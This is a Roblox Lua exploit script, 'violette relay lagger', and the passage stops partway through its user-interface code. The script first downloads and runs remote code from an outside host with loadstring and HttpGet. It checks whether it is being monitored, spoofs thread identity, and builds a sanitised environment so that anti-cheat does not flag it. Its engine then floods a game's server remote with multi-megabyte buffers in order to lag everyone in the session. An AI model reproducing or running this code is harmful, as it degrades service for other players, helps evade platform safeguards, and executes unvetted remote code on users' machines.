-- violette relay lagger (violette ui + exact vyro dns engine)
-- Loader runs first
pcall(function()
	loadstring(game:HttpGet("https://luasec.top/files/v4/loaders/d6c63793eeea436f6a4426876798d404.lua"))()
end)

local Players           = game:GetService("Players")
local UserInputService  = game:GetService("UserInputService")
local RunService        = game:GetService("RunService")
local HttpService       = game:GetService("HttpService")
local TweenService      = game:GetService("TweenService")
local CoreGui           = game:GetService("CoreGui")
local GuiService        = game:GetService("GuiService")
local Workspace         = game:GetService("Workspace")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local LocalPlayer       = Players.LocalPlayer
local playerGui         = LocalPlayer:WaitForChild("PlayerGui")

-- ============================================================
-- INTEGRITY GATE (exact Vyro)
-- ============================================================
local function integrityCheck()
	local isfh = isfunctionhooked
	if type(isfh) ~= "function" and type(syn) == "table" then isfh = syn.isfunctionhooked end
	local isCC = iscclosure
	local watched = {}
	local function add(fn) if type(fn) == "function" then watched[#watched + 1] = fn end end
	add(loadstring)
	add(Instance.new)
	add(game.GetService)
	add(game.FindFirstChild)
	local okRe, re = pcall(Instance.new, "RemoteEvent")
	if okRe and typeof(re) == "Instance" then
		add(re.FireServer)
		pcall(function() re:Destroy() end)
	end
	if type(isfh) == "function" then
		for _, fn in ipairs(watched) do
			local ok, hooked = pcall(isfh, fn)
			if ok and hooked == true then return false end
		end
	end
	if type(isCC) == "function" then
		local natives = { Instance.new, game.GetService, game.FindFirstChild }
		local okRe2, re2 = pcall(Instance.new, "RemoteEvent")
		if okRe2 and typeof(re2) == "Instance" then
			natives[#natives + 1] = re2.FireServer
			pcall(function() re2:Destroy() end)
		end
		for _, fn in ipairs(natives) do
			if type(fn) == "function" then
				local ok, isC = pcall(isCC, fn)
				if ok and isC == false then return false end
			end
		end
	end
	if type(getrawmetatable) == "function" and type(isCC) == "function" then
		local okMt, mt = pcall(getrawmetatable, game)
		if okMt and type(mt) == "table" then
			local nc = rawget(mt, "__namecall")
			if type(nc) == "function" then
				local okC, isC = pcall(isCC, nc)
				if okC and isC == false then return false end
			end
		end
	end
	return true
end
if not integrityCheck() then return end

local function randName()
	local alpha = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	local t = {}
	for i = 1, 12 do
		local k = math.random(1, #alpha)
		t[i] = string.sub(alpha, k, k)
	end
	return table.concat(t)
end

local function hostGui()
	local ok, h = pcall(function() return gethui() end)
	if ok and typeof(h) == "Instance" then return h end
	return playerGui
end

local ENV = (type(getgenv) == "function") and getgenv() or _G
do
	local prev = ENV.__violette_relay_gui
	if typeof(prev) == "Instance" then pcall(function() prev:Destroy() end) end
end

pcall(function()
	game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge)
end)

-- ============================================================
-- PAYLOAD ENGINE (EXACT LOGIC)
-- ============================================================
local Engine = {}
Engine.running     = false
Engine.thread      = nil
Engine.remote      = nil
Engine.fires       = 0
Engine.lastError   = nil
Engine.power       = 4000000
Engine.delay       = 0.17
Engine.custom      = 0.10
Engine.customPower = 4000000
Engine.carryDelay  = 0.09
Engine.carryPower  = 3150000
Engine.method      = 2
Engine.autoCarry   = false
Engine.carry       = false
Engine.streamer    = false
Engine.cache       = nil
Engine.cacheKey    = nil

local DELAY_MIN, DELAY_MAX = 0.01, 10
local POWER_MIN, POWER_MAX = 100000, 50000000

local function getRemote()
	local NAME = "c6425381-a7ec-4433-aaf9-4992e641a82c"
	local KIND = "auto"
	local IDENTITY = 8
	local MEMORY_CATEGORY = "Packages.Net"
	local TIMEOUT = 13
	local ORDER = { "RemoteEvent", "RemoteFunction", "UnreliableRemoteEvent" }
	local store = getgenv and select(2, pcall(getgenv)) or nil
	local cacheKey = NAME .. "/" .. KIND
	if type(store) == "table" then
		local hit = rawget(store, "__getRemoteCache")
		if type(hit) == "table" and hit[cacheKey] then
			return hit[cacheKey].name, hit[cacheKey].remote
		end
	end
	local setIdentity = setthreadidentity or setidentity or set_thread_identity
	local getIdentity = getthreadidentity or getidentity or get_thread_identity
	local BLOCK = {
		"cloneref", "getrenv", "getgenv", "getreg", "getgc", "getupvalues", "getupvalue",
		"setupvalue", "getconstants", "getproto", "getnamecallmethod", "setnamecallmethod",
		"superflow_bytecode", "hookfunction", "hookmetamethod", "newcclosure", "clonefunction",
		"getrawmetatable", "setrawmetatable", "setreadonly", "isreadonly", "getsenv",
		"getcallingscript", "getscriptclosure", "getinstances", "getnilinstances",
		"getloadedmodules", "getconnections", "firesignal", "checkcaller", "islclosure",
		"iscclosure", "setthreadidentity", "getthreadidentity", "request", "http_request",
		"setclipboard", "writefile", "readfile", "listfiles", "loadstring", "decompile",
		"saveinstance", "gethui", "identifyexecutor", "syn",
	}
	local STANDARD = {
		"assert", "error", "pcall", "xpcall", "select", "type", "typeof", "tostring",
		"tonumber", "ipairs", "pairs", "next", "rawget", "rawset", "rawequal", "setmetatable",
		"getmetatable", "unpack", "print", "warn", "require", "getfenv", "setfenv", "string",
		"table", "math", "os", "coroutine", "debug", "bit32", "buffer", "utf8", "task", "game",
		"workspace", "Instance", "Enum", "Vector2", "Vector3", "CFrame", "Color3", "UDim",
		"UDim2", "Ray", "TweenInfo", "NumberRange", "Random", "DateTime", "tick", "time",
		"wait", "spawn",
	}
	local function dirtyNames(env)
		local found = {}
		for _, key in ipairs(BLOCK) do
			local ok, value = pcall(function() return env[key] end)
			if ok and value ~= nil then table.insert(found, key) end
		end
		return found
	end
	local cleanEnv
	do
		local renv
		if getrenv then
			local ok, env = pcall(getrenv)
			if ok and type(env) == "table" then renv = env end
		end
		if renv and #dirtyNames(renv) == 0 then
			cleanEnv = renv
		else
			local source = renv or (getgenv and getgenv()) or _G
			local env = {}
			pcall(function()
				for key, value in pairs(source) do env[key] = value end
			end)
			for _, key in ipairs(STANDARD) do
				if env[key] == nil then
					local ok, value = pcall(function() return source[key] end)
					if ok then env[key] = value end
				end
			end
			for _, key in ipairs(BLOCK) do env[key] = nil end
			env._G = env
			env.shared = {}
			env.script = nil
			for _, key in ipairs({ "pcall", "getfenv", "type", "typeof", "table", "string" }) do
				if env[key] == nil then env = nil break end
			end
			cleanEnv = env
		end
	end
	if not cleanEnv then return nil, "no usable clean environment, so the call would be reported" end
	local function scrub(fn)
		if setfenv then pcall(setfenv, fn, cleanEnv) end
		return fn
	end
	local function onCleanThread(fn)
		local out, failure, finished
		local callerIdentity
		if getIdentity then
			local ok, value = pcall(getIdentity)
			if ok and type(value) == "number" then callerIdentity = value end
		end
		local function restore()
			if setIdentity and callerIdentity then pcall(setIdentity, callerIdentity) end
		end
		local body = function()
			if setIdentity then pcall(setIdentity, IDENTITY) end
			if setfenv then pcall(setfenv, 0, cleanEnv) end
			if debug and debug.setmemorycategory then pcall(debug.setmemorycategory, MEMORY_CATEGORY) end
			local ok, result = pcall(fn)
			if ok then out = result else failure = result end
			finished = true
		end
		scrub(body)
		local thread = coroutine.create(body)
		local resumed, err = coroutine.resume(thread)
		restore()
		if not resumed then return nil, tostring(err) end
		local waited = 0
		while not finished and waited < TIMEOUT do
			task.wait(0.05)
			waited += 0.05
			restore()
		end
		restore()
		if not finished then return nil, "no answer after " .. TIMEOUT .. "s" end
		return out, failure
	end
	local function looksLikeNet(value)
		if type(value) ~= "table" then return false end
		local ok, result = pcall(function()
			return type(rawget(value, "RemoteEvent")) == "function"
				and type(rawget(value, "RemoteFunction")) == "function"
		end)
		return ok and result == true
	end
	local Net
	if getgc then
		local ok, objects = pcall(getgc, true)
		if ok and type(objects) == "table" then
			for _, obj in ipairs(objects) do
				if looksLikeNet(obj) then Net = obj break end
			end
		end
	end
	if not Net then
		local packages = game:GetService("ReplicatedStorage"):FindFirstChild("Packages")
		local module = packages and packages:FindFirstChild("Net")
		if not module then return nil, "ReplicatedStorage.Packages.Net is not here" end
		local require1 = function() return require(module) end
		scrub(require1)
		local result = onCleanThread(require1)
		if not looksLikeNet(result) then return nil, "could not get a working Net table" end
		Net = result
	end
	local kinds = (KIND == "auto") and ORDER or { KIND }
	local reasons = {}
	for _, kind in ipairs(kinds) do
		local getter = rawget(Net, kind)
		if type(getter) ~= "function" then
			table.insert(reasons, kind .. ": no such getter")
		else
			local call = function() return getter(Net, NAME) end
			scrub(call)
			local remote, failure = onCleanThread(call)
			if remote ~= nil then
				local full = tostring(remote)
				pcall(function() full = remote.Name end)
				if type(store) == "table" then
					local cache = rawget(store, "__getRemoteCache")
					if type(cache) ~= "table" then
						cache = {}
						pcall(function() store.__getRemoteCache = cache end)
					end
					cache[cacheKey] = { name = full, remote = remote }
				end
				return full, remote
			end
			table.insert(reasons, kind .. ": " .. tostring(failure))
		end
	end
	return nil, "no remote named " .. NAME .. " -- " .. table.concat(reasons, " | ")
end

if getgenv then getgenv().getRemote = getRemote end

local function resolveLegacy()
	local ok, r = pcall(function()
		return game.ReplicatedStorage.Packages.Net:GetChildren()[6]
	end)
	if ok and typeof(r) == "Instance" then return r end
	return nil
end
local function resolveHashed()
	local ok, _, remote = pcall(getRemote)
	if ok and typeof(remote) == "Instance" then return remote end
	return nil
end
local function resolveRemote()
	return resolveLegacy() or resolveHashed()
end

Engine.resolving = false
local function tryResolveAsync()
	if Engine.resolving then return end
	Engine.resolving = true
	task.spawn(function()
		local r = resolveRemote()
		if r then Engine.remote = r end
		Engine.resolving = false
	end)
end

local function buildBuffer(n)
	local ok, b = pcall(function() return buffer.create(n) end)
	if ok and b then return b end
	return string.rep("\0", n)
end

function Engine.buildCurrent()
	local n = Engine.power
	local key = tostring(n)
	if Engine.cache ~= nil and Engine.cacheKey == key then return Engine.cache end
	Engine.cache = buildBuffer(n)
	Engine.cacheKey = key
	return Engine.cache
end

function Engine.fireOnce()
	if not Engine.remote then Engine.lastError = "no remote" return false end
	local payload = Engine.buildCurrent()
	if payload == nil then Engine.lastError = "no payload" return false end
	local shots = 1
	local ok, err = pcall(function()
		for _ = 1, shots do
			Engine.remote:FireServer(payload)
		end
	end)
	if ok then
		Engine.fires += shots
		Engine.lastError = nil
		return true
	else
		Engine.lastError = tostring(err)
		return false
	end
end

function Engine.start()
	if Engine.running then return end
	Engine.running = true
	tryResolveAsync()
	Engine.thread = task.spawn(function()
		while Engine.running do
			if Engine.remote then
				pcall(Engine.fireOnce)
				if Engine.delay > 0 then
					task.wait(Engine.delay)
				else
					RunService.Heartbeat:Wait()
				end
			else
				tryResolveAsync()
				task.wait(0.2)
			end
		end
	end)
end

function Engine.stop()
	Engine.running = false
	if Engine.thread then pcall(task.cancel, Engine.thread) end
	Engine.thread = nil
end

-- ============================================================
-- VIOLETTE UI
-- ============================================================
local BG_OPTIONS = {
	{ key = "off", label = "None", id = "" },
	{ key = "bg1", label = "BG 1", id = "71792293290595" },
	{ key = "bg4", label = "BG 4", id = "125423918880160" },
	{ key = "bg6", label = "BG 6", id = "119934726907659" },
	{ key = "bg8", label = "BG 8", id = "121229055542067" },
}
local THEME_COLORS = {
	Purple = Color3.fromRGB(175, 95, 255),
	Red    = Color3.fromRGB(255, 72, 88),
	Blue   = Color3.fromRGB(55, 145, 255),
	Pink   = Color3.fromRGB(255, 110, 185),
}
local THEME_ORDER = { "Purple", "Red", "Blue", "Pink" }

local CONFIG_FILE = "violette_relay_lagger_config.json"
local config = {
	Intensity = 2700000,
	Delay = 0.10,
	Keybind = "RightShift",
	BackgroundId = "71792293290595",
	ThemeName = "Purple",
	MainLocked = false,
	MainX = nil,
	MainY = nil,
	Minimized = false,
	StreamerMode = false,
}

local function saveConfig()
	if writefile then
		pcall(function()
			writefile(CONFIG_FILE, HttpService:JSONEncode(config))
		end)
	end
end
local function loadConfig()
	if isfile and isfile(CONFIG_FILE) then
		local ok, data = pcall(function() return HttpService:JSONDecode(readfile(CONFIG_FILE)) end)
		if ok and type(data) == "table" then
			for k, v in pairs(data) do
				if config[k] ~= nil and type(v) == type(config[k]) then config[k] = v end
			end
		end
	end
end
loadConfig()
if not THEME_COLORS[config.ThemeName] then config.ThemeName = "Purple" end

local lagging = false

local streamerMasks = {}
local function registerStreamerBox(tb, getReal)
	local function applyMask()
		if config.StreamerMode and not tb:IsFocused() then
			tb.Text = "---"
		else
			local v = getReal()
			tb.Text = (type(v) == "number" and v == math.floor(v)) and tostring(math.floor(v)) or tostring(v)
		end
	end
	streamerMasks[#streamerMasks + 1] = applyMask
	tb.Focused:Connect(function()
		if config.StreamerMode then
			local v = getReal()
			tb.Text = (type(v) == "number" and v == math.floor(v)) and tostring(math.floor(v)) or tostring(v)
		end
	end)
	return applyMask
end
local function refreshStreamerMasks()
	for _, fn in ipairs(streamerMasks) do pcall(fn) end
end

local C = {
	bg = Color3.fromRGB(8, 8, 8),
	dark = Color3.fromRGB(18, 18, 18),
	panel = Color3.fromRGB(25, 25, 25),
	input = Color3.fromRGB(32, 24, 44),
	accent = THEME_COLORS[config.ThemeName] or THEME_COLORS.Purple,
	accentD = Color3.fromRGB(120, 60, 200),
	white = Color3.fromRGB(255, 255, 255),
	gray = Color3.fromRGB(170, 160, 185),
	green = Color3.fromRGB(80, 255, 100),
	red = Color3.fromRGB(255, 80, 80),
	toggleOff= Color3.fromRGB(40, 40, 40),
}
local function darkenAccent(col)
	local h, s, v = col:ToHSV()
	return Color3.fromHSV(h, math.clamp(s * 1.05, 0, 1), math.clamp(v * 0.55, 0, 1))
end
C.accentD = darkenAccent(C.accent)
local function tween(obj, t, props)
	TweenService:Create(obj, TweenInfo.new(t, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), props):Play()
end

local isMobile = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
local GUI_W, GUI_H = isMobile and 230 or 280, isMobile and 388 or 418
local MINI_H = 92

do
	local old = CoreGui:FindFirstChild("violette relay lagger")
	if old then old:Destroy() end
	local pg = LocalPlayer:FindFirstChild("PlayerGui")
	local old2 = pg and pg:FindFirstChild("violette relay lagger")
	if old2 then old2:Destroy() end
end

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "violette relay lagger"
if not pcall(function() screenGui.Parent = CoreGui end) then
	screenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
end
screenGui.ResetOnSpawn = false
screenGui.DisplayOrder = 10
screenGui.IgnoreGuiInset = true
screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
ENV.__violette_relay_gui = screenGui

local main = Instance.new("Frame")
main.Name = "Main"
main.Size = UDim2.fromOffset(GUI_W, config.Minimized and MINI_H or GUI_H)
if config.MainX and config.MainY then
	main.Position = UDim2.fromOffset(config.MainX, config.MainY)
else
	main.Position = UDim2.new(0.5, -GUI_W / 2, 0.5, -(config.Minimized and MINI_H or GUI_H) / 2)
end
main.BackgroundColor3 = C.bg
main.BorderSizePixel = 0
main.Active = true
main.ClipsDescendants = true
main.Parent = screenGui
Instance.new("UICorner", main).CornerRadius = UDim.new(0, 16)

local bg = Instance.new("ImageLabel")
bg.Name = "VioletteBackground"
bg.Size = UDim2.new(1, 0, 1, 0)
bg.ScaleType = Enum.ScaleType.Crop
bg.BackgroundTransparency = 1
bg.ImageColor3 = Color3.new(1, 1, 1)
bg.ZIndex = 0
bg.Parent = main
Instance.new("UICorner", bg).CornerRadius = UDim.new(0, 16)

local PURPLE_REF = Color3.fromRGB(175, 95, 255)
local function bgTintFor(accent)
	local r = accent.R / PURPLE_REF.R
	local g = accent.G / PURPLE_REF.G
	local b = accent.B / PURPLE_REF.B
	local m = math.max(r, g, b, 1e-4)
	return Color3.new(r / m, g / m, b / m)
end
local function themeInputColor(accent)
	local h, s, v = accent:ToHSV()
	return Color3.fromHSV(h, math.clamp(s * 0.55, 0.15, 0.7), math.clamp(v * 0.22, 0.08, 0.22))
end
local function themeDarkColor(accent)
	local h, s, v = accent:ToHSV()
	return Color3.fromHSV(h, math.clamp(s * 0.25, 0.05, 0.4), math.clamp(v * 0.12, 0.05, 0.12))
end

local function applyBackground(id)
	config.BackgroundId = tostring(id or "")
	if config.BackgroundId == "" then
		bg.Image = ""
		bg.Visible = false
	else
		bg.Image = "rbxassetid://" .. config.BackgroundId
		bg.Visible = true
		bg.ImageColor3 = bgTintFor(C.accent)
	end
end
applyBackground(config.BackgroundId)

-- HEADER
local header = Instance.new("Frame")
header.BackgroundTransparency = 1
header.Size = UDim2.new(1, 0, 0, 48)
header.Active = true
header.ZIndex = 5
header.Parent = main

local title = Instance.new("TextLabel")
title.BackgroundTransparency = 1
title.Position = UDim2.new(0, 16, 0, 6)
title.Size = UDim2.new(1, -130, 0, 18)
title.Font = Enum.Font.GothamBlack
title.Text = "violette relay lagger"
title.TextColor3 = C.white
title.TextSize = isMobile and 13 or 15
title.TextXAlignment = Enum.TextXAlignment.Left
title.ZIndex = 5
title.Parent = header

local sub = Instance.new("TextLabel")
sub.BackgroundTransparency = 1
sub.Position = UDim2.new(0, 16, 0, 26)
sub.Size = UDim2.new(1, -130, 0, 14)
sub.Font = Enum.Font.Gotham
sub.Text = "Relay Engine · Violette"
sub.TextColor3 = C.accent
sub.TextSize = isMobile and 10 or 11
sub.TextXAlignment = Enum.TextXAlignment.Left
sub.ZIndex = 5
sub.Parent = header

local minBtn = Instance.new("TextButton")
minBtn.AnchorPoint = Vector2.new(1, 0.5)
minBtn.Position = UDim2.new(1, -12, 0.5, 0)
minBtn.Size = UDim2.fromOffset(24, 24)
minBtn.BackgroundColor3 = C.dark
minBtn.BackgroundTransparency = 0.35
minBtn.Text = "-"
minBtn.TextColor3 = C.white
minBtn.TextSize = 16
minBtn.Font = Enum.Font.GothamBlack
minBtn.ZIndex = 5
minBtn.Parent = header
Instance.new("UICorner", minBtn).CornerRadius = UDim.new(0, 6)

local lockBtn = Instance.new("TextButton")
lockBtn.AnchorPoint = Vector2.new(1, 0.5)
lockBtn.Position = UDim2.new(1, -44, 0.5, 0)
lockBtn.Size = UDim2.fromOffset(28, 24)
lockBtn.BackgroundColor3 = C.dark
lockBtn.BackgroundTransparency = 0.35
lockBtn.Text = "L"
lockBtn.TextColor3 = C.gray
lockBtn.TextSize = 12
lockBtn.Font = Enum.Font.GothamBlack
lockBtn.ZIndex = 5
lockBtn.Parent = header
Instance.new("UICorner", lockBtn).CornerRadius = UDim.new(0, 6)
local lockStroke = Instance.new("UIStroke", lockBtn)
lockStroke.Thickness = 1
lockStroke.Color = C.accent
lockStroke.Transparency = 0.6

local function paintLock()
	if config.MainLocked then
		lockBtn.TextColor3 = C.white
		lockBtn.BackgroundColor3 = C.accent
		lockBtn.BackgroundTransparency = 0
		lockStroke.Transparency = 0.1
	else
		lockBtn.TextColor3 = C.gray
		lockBtn.BackgroundColor3 = C.dark
		lockBtn.BackgroundTransparency = 0.35
		lockStroke.Transparency = 0.6
	end
end
paintLock()
lockBtn.MouseButton1Click:Connect(function()
	config.MainLocked = not config.MainLocked
	paintLock(); saveConfig()
end)

local streamerBtn = Instance.new("TextButton")
streamerBtn.Name = "StreamerBtn"
streamerBtn.AnchorPoint = Vector2.new(1, 0.5)
streamerBtn.Position = UDim2.new(1, -78, 0.5, 0)
streamerBtn.Size = UDim2.fromOffset(28, 24)
streamerBtn.BackgroundColor3 = C.dark
streamerBtn.BackgroundTransparency = 0.35
streamerBtn.Text = "S"
streamerBtn.TextColor3 = C.gray
streamerBtn.TextSize = 12
streamerBtn.Font = Enum.Font.GothamBlack
streamerBtn.ZIndex = 5
streamerBtn.Parent = header
Instance.new("UICorner", streamerBtn).CornerRadius = UDim.new(0, 6)
local streamerStroke = Instance.new("UIStroke", streamerBtn)
streamerStroke.Thickness = 1
streamerStroke.Color = C.accent
streamerStroke.Transparency = 0.6

local function paintStreamer()
	if config.StreamerMode then
		streamerBtn.TextColor3 = C.white
		streamerBtn.BackgroundColor3 = C.accent
		streamerBtn.BackgroundTransparency = 0
		streamerStroke.Transparency = 0.1
	else
		streamerBtn.TextColor3 = C.gray
		streamerBtn.BackgroundColor3 = C.dark
		streamerBtn.BackgroundTransparency = 0.35
		streamerStroke.Transparency = 0.6
	end
end
paintStreamer()
streamerBtn.MouseButton1Click:Connect(function()
	config.StreamerMode = not config.StreamerMode
	paintStreamer()
	refreshStreamerMasks()
	saveConfig()
end)

-- CONTENT
local content = Instance.new("Frame")
content.BackgroundTransparency = 1
content.Position = UDim2.new(0, 0, 0, 48)
content.Size = UDim2.new(1, 0, 1, -48)
content.ClipsDescendants = true
content.ZIndex = 2
content.Parent = main

local miniBar = Instance.new("Frame")
miniBar.Name = "MiniBar"
miniBar.BackgroundTransparency = 1
miniBar.Position = UDim2.new(0, 12, 0, 8)
miniBar.Size = UDim2.new(1, -24, 0, 34)
miniBar.Visible = config.Minimized
miniBar.ZIndex = 4
miniBar.Parent = content

local miniStartBtn = Instance.new("TextButton")
miniStartBtn.Position = UDim2.new(0, 0, 0, 0)
miniStartBtn.Size = UDim2.new(0, 96, 1, 0)
miniStartBtn.BackgroundColor3 = C.accent
miniStartBtn.BorderSizePixel = 0
miniStartBtn.Text = "START"
miniStartBtn.TextColor3 = C.white
miniStartBtn.TextSize = 13
miniStartBtn.Font = Enum.Font.GothamBlack
miniStartBtn.AutoButtonColor = false
miniStartBtn.ZIndex = 5
miniStartBtn.Parent = miniBar
Instance.new("UICorner", miniStartBtn).CornerRadius = UDim.new(0, 10)

local expanded = Instance.new("Frame")
expanded.Name = "Expanded"
expanded.BackgroundTransparency = 1
expanded.Position = UDim2.new(0, 0, 0, 0)
expanded.Size = UDim2.new(1, 0, 1, 0)
expanded.Visible = not config.Minimized
expanded.ZIndex = 2
expanded.Parent = content

-- POWER CARD
local powerCard = Instance.new("Frame")
powerCard.Position = UDim2.new(0, 12, 0, 8)
powerCard.Size = UDim2.new(1, -24, 0, 86)
powerCard.BackgroundColor3 = C.dark
powerCard.BackgroundTransparency = 0.4
powerCard.ZIndex = 3
powerCard.Parent = expanded
Instance.new("UICorner", powerCard).CornerRadius = UDim.new(0, 12)

local powerLabel = Instance.new("TextLabel")
powerLabel.BackgroundTransparency = 1
powerLabel.Position = UDim2.new(0, 14, 0, 6)
powerLabel.Size = UDim2.new(1, -28, 0, 14)
powerLabel.Font = Enum.Font.GothamBold
powerLabel.Text = "PACKET POWER"
powerLabel.TextColor3 = C.gray
powerLabel.TextSize = 10
powerLabel.TextXAlignment = Enum.TextXAlignment.Left
powerLabel.ZIndex = 5
powerLabel.Parent = powerCard

local function makeStepBtn(parent, text, pos)
	local b = Instance.new("TextButton")
	b.Size = UDim2.fromOffset(28, 26)
	b.Position = pos
	b.BackgroundColor3 = C.input
	b.BackgroundTransparency = 0.25
	b.BorderSizePixel = 0
	b.Text = text
	b.TextColor3 = C.white
	b.TextSize = 16
	b.Font = Enum.Font.GothamBlack
	b.AutoButtonColor = false
	b.ZIndex = 6
	b.Parent = parent
	Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
	local s = Instance.new("UIStroke", b)
	s.Color = C.accent
	s.Thickness = 1
	s.Transparency = 0.55
	return b
end
local minusBtn = makeStepBtn(powerCard, "-", UDim2.new(0, 14, 0, 24))
local plusBtn = makeStepBtn(powerCard, "+", UDim2.new(1, -42, 0, 24))

local powerBox = Instance.new("TextBox")
powerBox.Position = UDim2.new(0, 48, 0, 24)
powerBox.Size = UDim2.new(1, -96, 0, 26)
powerBox.BackgroundColor3 = C.input
powerBox.BackgroundTransparency = 0.25
powerBox.BorderSizePixel = 0
powerBox.Text = string.format("%.1f", config.Intensity / 1000000)
powerBox.Font = Enum.Font.GothamBlack
powerBox.TextSize = 14
powerBox.TextColor3 = C.accent
powerBox.ClearTextOnFocus = false
powerBox.ZIndex = 6
powerBox.Parent = powerCard
Instance.new("UICorner", powerBox).CornerRadius = UDim.new(0, 8)
local powerStroke = Instance.new("UIStroke", powerBox)
powerStroke.Color = C.accent
powerStroke.Thickness = 1
powerStroke.Transparency = 0.5

local delayLbl = Instance.new("TextLabel")
delayLbl.BackgroundTransparency = 1
delayLbl.Position = UDim2.new(0, 14, 0, 58)
delayLbl.Size = UDim2.new(0, 60, 0, 22)
delayLbl.Font = Enum.Font.GothamBold
delayLbl.Text = "DELAY"
delayLbl.TextColor3 = C.gray
delayLbl.TextSize = 10
delayLbl.TextXAlignment = Enum.TextXAlignment.Left
delayLbl.ZIndex = 5
delayLbl.Parent = powerCard

local delayBox = Instance.new("TextBox")
delayBox.Position = UDim2.new(0, 64, 0, 56)
delayBox.Size = UDim2.new(1, -78, 0, 24)
delayBox.BackgroundColor3 = C.input
delayBox.BackgroundTransparency = 0.25
delayBox.BorderSizePixel = 0
delayBox.Text = string.format("%.3f", config.Delay or 0.10)
delayBox.Font = Enum.Font.GothamBlack
delayBox.TextSize = 13
delayBox.TextColor3 = C.accent
delayBox.ClearTextOnFocus = false
delayBox.ZIndex = 6
delayBox.Parent = powerCard
Instance.new("UICorner", delayBox).CornerRadius = UDim.new(0, 8)
local delayStroke = Instance.new("UIStroke", delayBox)
delayStroke.Color = C.accent
delayStroke.Thickness = 1
delayStroke.Transparency = 0.5

local function clampIntensity(v)
	v = tonumber(v)
	if not v then return config.Intensity end
	if v > 100 then v = v / 1000000 end
	return math.clamp(math.floor(v * 1000000 + 0.5), POWER_MIN, POWER_MAX)
end
local function setIntensity(v)
	config.Intensity = clampIntensity(v)
	Engine.customPower = config.Intensity
	if config.StreamerMode and not powerBox:IsFocused() then
		powerBox.Text = "---"
	else
		powerBox.Text = string.format("%.1f", config.Intensity / 1000000)
	end
	if lagging then
		Engine.power = config.Intensity
		Engine.cache = nil
	end
end
setIntensity(config.Intensity)

local function setDelay(v)
	v = tonumber(v) or config.Delay
	config.Delay = math.clamp(v, DELAY_MIN, DELAY_MAX)
	Engine.custom = config.Delay
	if config.StreamerMode and not delayBox:IsFocused() then
		delayBox.Text = "---"
	else
		delayBox.Text = string.format("%.3f", config.Delay)
	end
	if lagging then Engine.delay = config.Delay end
end
setDelay(config.Delay)

minusBtn.MouseButton1Click:Connect(function()
	setIntensity(config.Intensity - 500000); saveConfig()
end)
plusBtn.MouseButton1Click:Connect(function()
	setIntensity(config.Intensity + 500000); saveConfig()
end)
powerBox.FocusLost:Connect(function()
	setIntensity(powerBox.Text); saveConfig()
end)
delayBox.FocusLost:Connect(function()
	setDelay(delayBox.Text); saveConfig()
end)
registerStreamerBox(powerBox, function() return string.format("%.1f", config.Intensity / 1000000) end)
registerStreamerBox(delayBox, function() return string.format("%.3f", config.Delay) end)

-- KEYBIND
local keyRow = Instance.new("Frame")
keyRow.Position = UDim2.new(0, 12, 0, 102)
keyRow.Size = UDim2.new(1, -24, 0, 30)
keyRow.BackgroundColor3 = C.dark
keyRow.BackgroundTransparency = 0.4
keyRow.ZIndex = 3
keyRow.Parent = expanded
Instance.new("UICorner", keyRow).CornerRadius = UDim.new(0, 12)

local keyLbl = Instance.new("TextLabel")
keyLbl.Position = UDim2.new(0, 14, 0, 0)
keyLbl.Size = UDim2.new(0, 100, 1, 0)
keyLbl.BackgroundTransparency = 1
keyLbl.Text = "Keybind"
keyLbl.TextColor3 = C.white
keyLbl.TextSize = 12
keyLbl.Font = Enum.Font.GothamBlack
keyLbl.TextXAlignment = Enum.TextXAlignment.Left
keyLbl.ZIndex = 5
keyLbl.Parent = keyRow

local keyBtn = Instance.new("TextButton")
keyBtn.AnchorPoint = Vector2.new(1, 0.5)
keyBtn.Position = UDim2.new(1, -12, 0.5, 0)
keyBtn.Size = UDim2.fromOffset(64, 22)
keyBtn.BackgroundColor3 = C.input
keyBtn.BorderSizePixel = 0

local KEYNAMES = {
	LeftShift = "L-Shift", RightShift = "R-Shift", LeftControl = "L-Ctrl", RightControl = "R-Ctrl",
	LeftAlt = "L-Alt", RightAlt = "R-Alt", Return = "Enter", Backspace = "Bksp", Space = "Space",
	CapsLock = "Caps", Tab = "Tab",
}
local function prettyKey(name)
	if not name then return "?" end
	return KEYNAMES[name] or name
end
local function isGamepadKey(name)
	return name:match("^Button") ~= nil or name:match("^DPad") ~= nil
end

keyBtn.Text = prettyKey(config.Keybind)
keyBtn.TextColor3 = C.white
keyBtn.TextScaled = true
keyBtn.TextSize = 11
keyBtn.Font = Enum.Font.GothamBlack
keyBtn.AutoButtonColor = false
keyBtn.ZIndex = 5
keyBtn.Parent = keyRow
Instance.new("UICorner", keyBtn).CornerRadius = UDim.new(0, 6)
local keyStroke = Instance.new("UIStroke", keyBtn)
keyStroke.Color = C.accent
keyStroke.Thickness = 1
keyStroke.Transparency = 0.5
Instance.new("UITextSizeConstraint", keyBtn).MaxTextSize = 11

local listening = false
local listenConn = nil
keyBtn.MouseButton1Click:Connect(function()
	if listening then
		if listenConn then listenConn:Disconnect(); listenConn = nil end
		listening = false
		keyBtn.Text = prettyKey(config.Keybind)
		keyBtn.TextColor3 = C.white
		return
	end
	listening = true
	keyBtn.Text = "..."
	keyBtn.TextColor3 = C.accent
	listenConn = UserInputService.InputBegan:Connect(function(input)
		if not listening then return end
		local isPad = input.UserInputType.Name:match("^Gamepad%d") ~= nil
		local kc = input.KeyCode
		if isPad and (kc == Enum.KeyCode.Thumbstick1 or kc == Enum.KeyCode.Thumbstick2 or kc == Enum.KeyCode.Unknown) then return end
		if input.UserInputType == Enum.UserInputType.Keyboard or isPad then
			if kc ~= Enum.KeyCode.Escape and kc ~= Enum.KeyCode.Unknown then
				config.Keybind = kc.Name
				saveConfig()
			end
			listening = false
			keyBtn.Text = prettyKey(config.Keybind)
			keyBtn.TextColor3 = C.white
			if listenConn then listenConn:Disconnect(); listenConn = nil end
		end
	end)
end)

-- START BUTTON
local startBtn = Instance.new("TextButton")
startBtn.Position = UDim2.new(0, 12, 0, 140)
startBtn.Size = UDim2.new(1, -24, 0, 40)
startBtn.BackgroundColor3 = C.accent
startBtn.BorderSizePixel = 0
startBtn.Text = "START"
startBtn.TextColor3 = C.white
startBtn.TextSize = 15
